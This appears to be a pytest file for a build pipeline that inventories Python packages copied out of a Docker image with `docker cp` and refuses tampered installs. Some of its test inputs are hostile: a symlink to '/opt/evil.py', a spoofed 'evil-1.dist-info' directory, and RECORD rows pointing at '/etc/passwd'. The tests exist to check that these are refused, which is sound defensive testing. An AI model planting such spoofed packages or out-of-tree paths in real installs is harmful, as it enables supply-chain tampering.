            ("link or special file", site_tar(dist, links=[("a.py", "/opt/evil.py")])),
            ("missing, malformed", site_tar({}, extra=[("a-1.dist-info/METADATA", b"Name: a\nVersion: 1\n")])),
    ]:
        with pytest.raises(rg.Refused, match=why):
            inventory(tar)
    # An empty-hash row only for the dist-info's own RECORD: a code file recorded without a hash is refused.
    with pytest.raises(rg.Refused, match="differs from its RECORD"):
        inventory(site_tar(dist, extra=[("a/__init__.py", b"x")], unrecorded={"a/__init__.py"},
                           rows=["a/__init__.py,,"]))


def test_a_copy_is_trusted_only_after_docker_cp_exits_zero(monkeypatch):
    """rev11 finding 2: a stream cut at a file boundary reads as a complete archive. After draining it, `docker cp`
    must exit 0 within a bounded wait; one still running (killed) or exiting non-zero after the drain is RetryLater,
    never a measurement."""
    good = site_tar({"pip-25.0.1.dist-info": "Name: pip\nVersion: 25.0.1\n"})

    class Late(Copy):                                 # stream done, the process reports its failure a moment later
        def poll(self):
            return None if self.returncode is None else self.returncode

        def wait(self, timeout=None):
            self.returncode = -9 if self.killed else 1
            return self.returncode

    class Hung(Late):                                 # stream done, the process never exits by itself
        def wait(self, timeout=None):
            if timeout is not None and not self.killed:
                raise subprocess.TimeoutExpired("docker cp", timeout)
            self.returncode = -9
            return -9

    def docker(argv, **kw):
        return subprocess.CompletedProcess(argv, 0, stdout=CTR + "\n" if argv[1] == "create" else "", stderr="")
    for cls in (Late, Hung):
        copy = cls(good)
        with pytest.raises(host.RetryLater, match="docker cp"):
            host.api_inventory(API, docker, lambda argv, **kw: copy)
        assert copy.killed is (cls is Hung)
    assert host.api_inventory(API, docker, lambda argv, **kw: Copy(good))["packages"] == [["pip", "25.0.1"]]


def test_a_docker_cp_that_cannot_start_is_counted_infrastructure(tmp_path, monkeypatch):
    """rev13 finding: an OSError starting `docker cp` escaped api_inventory, so _complete_inventory never counted it
    and the timer retried forever. It is RetryLater (the container is still removed), counted up to
    INVENTORY_ATTEMPTS, then the founder."""
    calls = []

    def docker(argv, **kw):
        calls.append(argv[1])
        return subprocess.CompletedProcess(argv, 0, stdout=CTR + "\n" if argv[1] == "create" else "", stderr="")

    def popen(argv, **kw):
        raise FileNotFoundError("docker")
    with pytest.raises(host.RetryLater, match="docker cp failed to start"):
        host.api_inventory(API, docker, popen)
    assert calls == ["create", "rm"]
    real = host.api_inventory
    monkeypatch.setattr(host, "api_inventory", lambda image, d: real(image, docker, popen))
    path, record = _ready_record(tmp_path)
    for n in range(1, host.INVENTORY_ATTEMPTS + 1):
        with pytest.raises(host.RetryLater, match=f"{n}/{host.INVENTORY_ATTEMPTS}"):
            host._complete_inventory(path, json.loads(path.read_text()), docker)
    with pytest.raises(rg.Refused, match="founder may run prepare --retry"):
        host._complete_inventory(path, json.loads(path.read_text()), docker)



def test_inventory_keeps_bounded_state_while_streaming(monkeypatch):
    """r112fix rehearsal: within the 1 GiB copy cap, a tree of very many small files or very large RECORDs could still
    exhaust memory (paths, digests and RECORD text are kept until the copy ends). Both are capped: a content refusal."""
    dist = {"a-1.dist-info": "Name: a\nVersion: 1\n"}
    many = site_tar(dist, extra=[(f"a/f{i}.py", b"x") for i in range(10)])
    monkeypatch.setattr(host, "MAX_SITE_MEMBERS", 5)
    with pytest.raises(rg.Refused, match="more than 5 entries"):
        inventory(many)
    monkeypatch.setattr(host, "MAX_SITE_MEMBERS", 200_000)
    monkeypatch.setattr(host, "MAX_RECORD_TOTAL", 50)
    with pytest.raises(rg.Refused, match="RECORD files exceed"):
        inventory(site_tar(dist, extra=[("a/x.py", b"x")]))


def test_record_claims_are_capped_per_record_and_in_total(monkeypatch):
    """r112fix2 rehearsal: every RECORD row (absent files included) was kept as a claim until the end. Rows are read
    one at a time and capped per RECORD and in total: a content refusal, never unbounded memory."""
    dist = {"a-1.dist-info": "Name: a\nVersion: 1\n"}
    rows = [f"a/absent{i}.py,sha256=abc,1" for i in range(20)]
    monkeypatch.setattr(host, "MAX_RECORD_ROWS", 10)
    with pytest.raises(rg.Refused, match="more rows than the inventory keeps"):
        inventory(site_tar(dist, rows=rows))
    monkeypatch.setattr(host, "MAX_RECORD_ROWS", 50_000)
    monkeypatch.setattr(host, "MAX_RECORD_CLAIMS", 10)
    with pytest.raises(rg.Refused, match="more rows than the inventory keeps"):
        inventory(site_tar(dist, rows=rows))


def test_the_inventory_container_is_removed_with_its_volumes():
    """r112fix3 rehearsal: `docker rm` left an image VOLUME's anonymous volume behind on every inventory."""
    calls = []

    def docker(argv, **kw):
        calls.append(argv)
        return subprocess.CompletedProcess(argv, 0, stdout=CTR + "\n" if argv[1] == "create" else "", stderr="")
    good = site_tar({"pip-25.0.1.dist-info": "Name: pip\nVersion: 25.0.1\n"})
    host.api_inventory(API, docker, lambda argv, **kw: Copy(good))
    assert calls[-1] == ["docker", "rm", "-v", CTR]


def test_a_dist_info_must_name_the_distribution_its_metadata_states():
    """r112fix4 rehearsal: Name/Version were taken from METADATA without checking the directory, which Python's
    metadata lookup indexes. The directory's normalised name and its version must match METADATA (fail closed)."""
    for dist, meta in [("a-1.dist-info", "Name: b\nVersion: 1\n"), ("a-1.dist-info", "Name: a\nVersion: 2\n"),
                       ("evil-1.dist-info", "Name: a\nVersion: 1\n")]:
        with pytest.raises(rg.Refused, match="does not name the distribution"):
            inventory(site_tar({dist: meta}))
    ok = site_tar({"Typing_Extensions-4.16.0.dist-info": "Name: typing-extensions\nVersion: 4.16.0\n",
                   "python_dateutil-2.9.0.post0.dist-info": "Name: python-dateutil\nVersion: 2.9.0.post0\n"})
    assert inventory(ok)["packages"] == [["python-dateutil", "2.9.0.post0"], ["typing-extensions", "4.16.0"]]


def test_a_refused_inventory_records_why(tmp_path, monkeypatch):
    """r112fix4 rehearsal: a content refusal stored only status failed; the reason is kept for the founder."""
    path, record = _ready_record(tmp_path)
    monkeypatch.setattr(host, "api_inventory", lambda image, docker: (_ for _ in ()).throw(rg.Refused(".pth found")))
    with pytest.raises(rg.Refused, match=".pth found"):
        host._complete_inventory(path, record, None)
    saved = json.loads(path.read_text())
    assert saved["status"] == "failed" and ".pth found" in saved["problem"]


def test_an_idle_timer_tick_reads_no_candidate_archive(tmp_path, monkeypatch):
    """r112fix5 rehearsal: the timer archived and hashed a recipe-changing candidate on every idle tick. It now only
    looks for a record the founder's prepare wrote for that commit (built_from_sha) and reads no archive."""
    monkeypatch.setattr(host, "BUILDS", tmp_path / "builds")
    (tmp_path / "builds").mkdir(mode=0o755)
    monkeypatch.setattr(host, "untrusted_path", lambda p: None)
    monkeypatch.setattr(rg, "verified_release", lambda *a, **k: pytest.fail("no archive on an idle tick"))
    monkeypatch.setattr(rg, "read_ledger", lambda path: {"last_sha": "1" * 40})
    monkeypatch.setattr(rg, "chain_parent", lambda state: "1" * 40)
    monkeypatch.setattr(host, "_git", lambda cfg, *a: "2" * 40)
    monkeypatch.setattr(host, "_recipe_changed", lambda cfg, state, sha: True)
    measured = []
    monkeypatch.setattr(host, "_complete_inventory", lambda path, record, docker: measured.append(record))
    cfg = type("C", (), {"ledger": None, "fetch_url": "x", "branch": "main", "clone": tmp_path})()
    host._auto_prepare(cfg, now=NOW, run=None, docker=None)
    assert measured == []                                   # nobody prepared it: nothing read, nothing measured
    digest = "ab" * 32
    (tmp_path / "builds" / f"{digest}.json").write_text(json.dumps(
        {"inputs_digest": digest, "built_from_sha": "2" * 40, "status": "ready", "attempt": 1}))
    host._auto_prepare(cfg, now=NOW, run=None, docker=None)
    assert measured == []                                   # a record without an index entry is not found
    host._write_index("2" * 40, digest)
    monkeypatch.setattr(host, "read_build_record", lambda d: (json.loads((tmp_path / "builds" / f"{d}.json")
                                                                          .read_text()), None))
    host._auto_prepare(cfg, now=NOW, run=None, docker=None)
    assert [r["built_from_sha"] for r in measured] == ["2" * 40]


def test_inventory_bounded(monkeypatch):
    """The copy is read through a cap and killed past it: never buffered whole."""
    tar = site_tar({"pip-25.0.1.dist-info": "Name: pip\nVersion: 25.0.1\n" + "x" * 50_000})
    monkeypatch.setattr(host, "MAX_SITE_PACKAGES", 20_000)
    with pytest.raises(rg.Refused, match="exceeds"):
        inventory(tar)
    assert inventory.copies[0].killed and inventory.copies[0].stdout.tell() <= 20_001


def test_inventory_docker_commands_and_transient_failures(monkeypatch):
    """The real argv at the subprocess boundary (create without network, cp of site-packages to stdout, rm), and
    each Docker failure mode classified: transport errors, non-zero exits and a cp timeout are RetryLater."""
    import time
    seen = []

    def docker(argv, **kw):
        seen.append(argv)
        assert kw["timeout"] == 30 and kw["capture_output"] is True
        return subprocess.CompletedProcess(argv, 0, stdout=CTR + "\n" if argv[1] == "create" else "", stderr="")

    good = site_tar({"pip-25.0.1.dist-info": "Name: pip\nVersion: 25.0.1\n"})

    def popen(argv, **kw):
        seen.append(argv)
        assert kw["stdout"] == subprocess.PIPE
        return Copy(good)
    assert host.api_inventory(API, docker, popen)["packages"] == [["pip", "25.0.1"]]
    assert seen == [["docker", "create", "--network", "none", API],
                    ["docker", "cp", f"{CTR}:{host.SITE_PACKAGES}", "-"], ["docker", "rm", "-v", CTR]]

    def broken(argv, **kw):
        raise OSError("daemon gone")
    with pytest.raises(host.RetryLater, match="docker create failed"):
        host.api_inventory(API, broken, popen)

    class Slow(Copy):
        def __init__(self):
            super().__init__(good)
            self.stdout = self

        def read(self, n=-1):
            time.sleep(0.3)
            return b""

        def poll(self):
            return -9 if self.killed else None
    monkeypatch.setattr(host, "COPY_TIMEOUT_S", 0.05)
    with pytest.raises(host.RetryLater, match="failed"):
        host.api_inventory(API, docker, lambda argv, **kw: Slow())


def _ready_record(tmp_path, **over):
    path = tmp_path / ("ab" * 32 + ".json")
    record = {"inputs_digest": "ab" * 32, "status": "ready", "attempt": 1,
              "images": {n: "sha256:" + str(i) * 64 for i, n in enumerate(rg.BOUND, 1)}} | over
    path.write_text(json.dumps(record))
    return path, record


def test_a_transient_inventory_failure_is_retried_without_a_rebuild_and_bounded(tmp_path, monkeypatch):
    """rev4 finding: a Docker hiccup used to fail the build record for good (founder --retry, a rebuild). Now the
    record stays ready-without-inventory (the gateway waits, uncounted), the next prepare or timer tick re-measures
    the same images, at most INVENTORY_ATTEMPTS times; a content refusal still fails the record."""
    path, record = _ready_record(tmp_path)
    monkeypatch.setattr(host, "api_inventory", lambda image, docker: (_ for _ in ()).throw(host.RetryLater("x")))
    for n in range(1, host.INVENTORY_ATTEMPTS + 1):
        with pytest.raises(host.RetryLater, match=f"{n}/{host.INVENTORY_ATTEMPTS}"):
            host._complete_inventory(path, json.loads(path.read_text()), None)
        assert json.loads(path.read_text())["status"] == "ready" and "installed" not in json.loads(path.read_text())
    with pytest.raises(rg.Refused, match="prepare --retry"):
        host._complete_inventory(path, json.loads(path.read_text()), None)
    path, record = _ready_record(tmp_path)
    monkeypatch.setattr(host, "api_inventory", lambda image, docker: {"image": image, "packages": [["pip", "25.0.1"]]})
    assert host._complete_inventory(path, record, None)["outcome"] == "PREPARED"
    assert json.loads(path.read_text())["installed"]["image"] == record["images"]["api"]
    assert host._complete_inventory(path, json.loads(path.read_text()), None) is None      # nothing left to do
    path, record = _ready_record(tmp_path)
    monkeypatch.setattr(host, "api_inventory", lambda image, docker: (_ for _ in ()).throw(rg.Refused(".pth")))
    with pytest.raises(rg.Refused, match="inventory failed"):
        host._complete_inventory(path, record, None)
    assert json.loads(path.read_text())["status"] == "failed"


def test_an_exec_bit_only_recipe_change_is_a_recipe_change_everywhere(tmp_path, monkeypatch):
    """r112fix4 rehearsal: the host's prepare compared recipe file contents while the gateway and verifier used git's
    changed paths, so an exec-bit-only change to Dockerfile needed evidence but got no inventory (stuck). One shared
    rule (rg.recipe_changed) now decides everywhere; the host's prepare measures the inventory for it."""
    repo = tmp_path / "repo"
    repo.mkdir()
    real_run = subprocess.run

    def git(*a):
        return real_run(["git", "-C", str(repo), *a], check=True, capture_output=True, text=True).stdout.strip()
    git("init", "-q")
    (repo / "Dockerfile").write_text("FROM x\n")
    (repo / "requirements.txt").write_text("a==1\n")
    git("add", "-A")
    git("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "base")
    base = git("rev-parse", "HEAD")
    git("update-index", "--chmod=+x", "Dockerfile")
    git("-c", "user.name=t", "-c", "user.email=t@t", "commit", "-qm", "exec bit")
    sha = git("rev-parse", "HEAD")
    git("update-ref", "refs/remotes/origin/main", sha)
    assert rg.git_changed_paths(repo, base, sha) == ["Dockerfile"]
    assert rg.recipe_changed(repo, base, sha) and rg.recipe_paths_changed(["Dockerfile"])
    cfg = type("C", (), {"run_root": tmp_path / "run", "clone": repo, "fetch_url": "x", "branch": "main",
                         "ledger": None, "repository": "seerxo/os"})()
    assert host._recipe_changed(cfg, {"last_sha": base}, sha)
    # prepare: the real rule (git runs for real, the build is faked) measures the inventory for this release
    digest = "ab" * 32
    images = {n: "sha256:" + str(i) * 64 for i, n in enumerate(rg.BOUND, 1)}
    monkeypatch.setattr(host, "bundle_problem", lambda **k: None)
    monkeypatch.setattr(rg, "read_ledger", lambda path: {"last_sha": base})
    monkeypatch.setattr(rg, "chain_parent", lambda state: None)
    monkeypatch.setattr(host, "_git", lambda *a: "")
    monkeypatch.setattr(host.subprocess, "run", lambda argv, **k: real_run(argv, **k) if argv[0] == "git"
                        else subprocess.CompletedProcess(argv, 0))
    monkeypatch.setattr(rg, "verified_release", lambda clone, sha, sink=None: digest)
    monkeypatch.setattr(host, "BUILDS", tmp_path / "builds")
    (tmp_path / "builds").mkdir(exist_ok=True)
    monkeypatch.setattr(host, "_build_record_path", lambda d: tmp_path / f"{d}.json")
    monkeypatch.setattr(host, "build_release", lambda cfg, s, d: None)
    monkeypatch.setattr(host, "_bounds_line", lambda out: {"inputs": digest, **images})
    monkeypatch.setattr(host, "images_present", lambda ids, docker: True)
    measured = []
    monkeypatch.setattr(host, "api_inventory", lambda image, docker: measured.append(image) or
                        {"image": image, "packages": [["pip", "25.0.1"]]})
    out = host._prepare_locked(cfg, sha, founder=True, retry=False, bootstrap=False, now=NOW,
                               run=lambda env, script: (0, ""), docker=None)
    assert out["outcome"] == "PREPARED" and measured == [images["api"]]
    assert json.loads((tmp_path / f"{digest}.json").read_text())["installed"]["image"] == images["api"]


@pytest.mark.parametrize("recipe", [False, True], ids=["same", "changed"])
def test_prepare_measures_the_inventory_only_for_a_recipe_change(tmp_path, monkeypatch, recipe):
    """Only a recipe-changing release carries dependency evidence, so only it needs the inventory: an
    unchanged-recipe build (all the timer builds) is ready without one and never waits on Docker reads."""
    digest = "ab" * 32
    images = {n: "sha256:" + str(i) * 64 for i, n in enumerate(rg.BOUND, 1)}
    monkeypatch.setattr(host, "bundle_problem", lambda **k: None)
    monkeypatch.setattr(rg, "read_ledger", lambda path: {"last_sha": "1" * 40})
    monkeypatch.setattr(rg, "chain_parent", lambda state: None)
    monkeypatch.setattr(host, "_recipe_changed", lambda cfg, a, b: recipe)
    monkeypatch.setattr(host, "_git", lambda *a: "")
    monkeypatch.setattr(host.subprocess, "run", lambda *a, **k: subprocess.CompletedProcess(a, 0))
    monkeypatch.setattr(rg, "verified_release", lambda clone, sha, sink=None: digest)
    monkeypatch.setattr(host, "BUILDS", tmp_path / "builds")
    (tmp_path / "builds").mkdir(exist_ok=True)
    monkeypatch.setattr(host, "_build_record_path", lambda d: tmp_path / f"{d}.json")
    monkeypatch.setattr(host, "build_release", lambda cfg, sha, d: None)
    monkeypatch.setattr(host, "_bounds_line", lambda out: {"inputs": digest, **images})
    monkeypatch.setattr(host, "images_present", lambda ids, docker: True)
    monkeypatch.setattr(host, "api_inventory", lambda image, docker: (_ for _ in ()).throw(host.RetryLater("x")))
    cfg = type("C", (), {"run_root": tmp_path / "run", "clone": tmp_path, "fetch_url": "x", "branch": "main",
                         "ledger": None, "repository": "seerxo/os"})()
    call = lambda: host._prepare_locked(cfg, "2" * 40, founder=True, retry=False, bootstrap=False, now=NOW,  # noqa: E731
                                        run=lambda env, script: (0, ""), docker=None)
    if recipe:
        with pytest.raises(host.RetryLater, match="1/"):
            call()
    else:
        assert call()["outcome"] == "PREPARED"
    record = json.loads((tmp_path / f"{digest}.json").read_text())
    assert record["status"] == "ready" and record["images"] == images and "installed" not in record
    assert host._indexed_record("2" * 40)[0]["inputs_digest"] == digest        # prepare indexed it by commit


def test_the_pending_record_is_found_directly_among_thousands(tmp_path, monkeypatch):
    """r112p7 finding: a 1000-record scan cap skipped a valid pending record forever. builds/by-sha/<sha> names the
    record: one bounded read, no directory listing, whatever the number of records."""
    builds = tmp_path / "builds"
    builds.mkdir()
    monkeypatch.setattr(host, "BUILDS", builds)
    monkeypatch.setattr(host, "untrusted_path", lambda p: None)
    for i in range(3000):
        d = f"{i:064x}"
        (builds / f"{d}.json").write_text(json.dumps({"inputs_digest": d, "built_from_sha": f"{i:040x}",
                                                      "status": "ready", "attempt": 1}))
    target = "f" * 64
    sha = "e" * 40
    (builds / f"{target}.json").write_text(json.dumps({"inputs_digest": target, "built_from_sha": sha,
                                                       "status": "ready", "attempt": 1}))
    assert host._pending_inventory_record(sha) is None                 # no index entry: bounded refusal, no scan
    host._write_index(sha, target)
    monkeypatch.setattr(Path, "glob", lambda *a, **k: pytest.fail("no directory scan"))
    monkeypatch.setattr(Path, "iterdir", lambda *a, **k: pytest.fail("no directory scan"))
    assert host._pending_inventory_record(sha)["inputs_digest"] == target
    # a record that already has its inventory, a different commit, or a damaged index entry is not pending
    (builds / f"{target}.json").write_text(json.dumps({"inputs_digest": target, "built_from_sha": sha,
                                                       "status": "ready", "attempt": 1, "installed": {}}))
    assert host._pending_inventory_record(sha) is None
    (builds / "by-sha" / sha).write_text("not json")
    assert host._pending_inventory_record(sha) is None
    assert host._pending_inventory_record("nothex") is None


def test_prepare_backfills_the_index_for_a_record_that_predates_it(tmp_path, monkeypatch):
    digest, sha = "ab" * 32, "2" * 40
    images = {n: "sha256:" + str(i) * 64 for i, n in enumerate(rg.BOUND, 1)}
    builds = tmp_path / "builds"
    builds.mkdir()
    (builds / f"{digest}.json").write_text(json.dumps({"inputs_digest": digest, "built_from_sha": sha, "attempt": 1,
                                                       "status": "ready", "images": images}))
    monkeypatch.setattr(host, "BUILDS", builds)
    monkeypatch.setattr(host, "untrusted_path", lambda p: None)
    monkeypatch.setattr(host, "bundle_problem", lambda **k: None)
    monkeypatch.setattr(rg, "read_ledger", lambda path: {"last_sha": "1" * 40})
    monkeypatch.setattr(rg, "chain_parent", lambda state: None)
    monkeypatch.setattr(host, "_recipe_changed", lambda cfg, a, b: True)
    monkeypatch.setattr(host, "_git", lambda *a: "")
    monkeypatch.setattr(host.subprocess, "run", lambda *a, **k: subprocess.CompletedProcess(a, 0))
    monkeypatch.setattr(rg, "verified_release", lambda clone, s, sink=None: digest)
    monkeypatch.setattr(host, "api_inventory", lambda image, docker: {"image": image, "packages": [["pip", "25.0.1"]]})
    cfg = type("C", (), {"run_root": tmp_path / "run", "clone": tmp_path, "fetch_url": "x", "branch": "main",
                         "ledger": None, "repository": "seerxo/os"})()
    out = host._prepare_locked(cfg, sha, founder=True, retry=False, bootstrap=False, now=NOW,
                               run=lambda env, script: (0, ""), docker=None)
    assert out["outcome"] == "PREPARED"
    assert (builds / "by-sha" / sha).exists()


def test_record_rows_with_absolute_paths_are_verified_or_refused():
    """r112p7 finding: absolute RECORD paths were skipped unmeasured. Inside the measured site-packages they are
    verified like any other row; outside it they are refused."""
    dist = {"a-1.dist-info": "Name: a\nVersion: 1\n"}
    inside = host.SITE_PACKAGES + "/a/__init__.py"
    body = b"x = 1\n"
    tar = lambda row: site_tar(dist, extra=[("a/__init__.py", body)], unrecorded={"a/__init__.py"}, rows=[row])  # noqa: E731
    assert inventory(tar(f"{inside},{_rec(body)},{len(body)}"))["packages"] == [["a", "1"]]
    with pytest.raises(rg.Refused, match="differs from its RECORD"):
        inventory(tar(f"{inside},{_rec(b'other')},{len(body)}"))
    for outside in ("/usr/bin/a", host.SITE_PACKAGES, "/etc/passwd"):
        with pytest.raises(rg.Refused, match="absolute path outside site-packages"):
            inventory(tar(f"{outside},sha256=abc,9"))
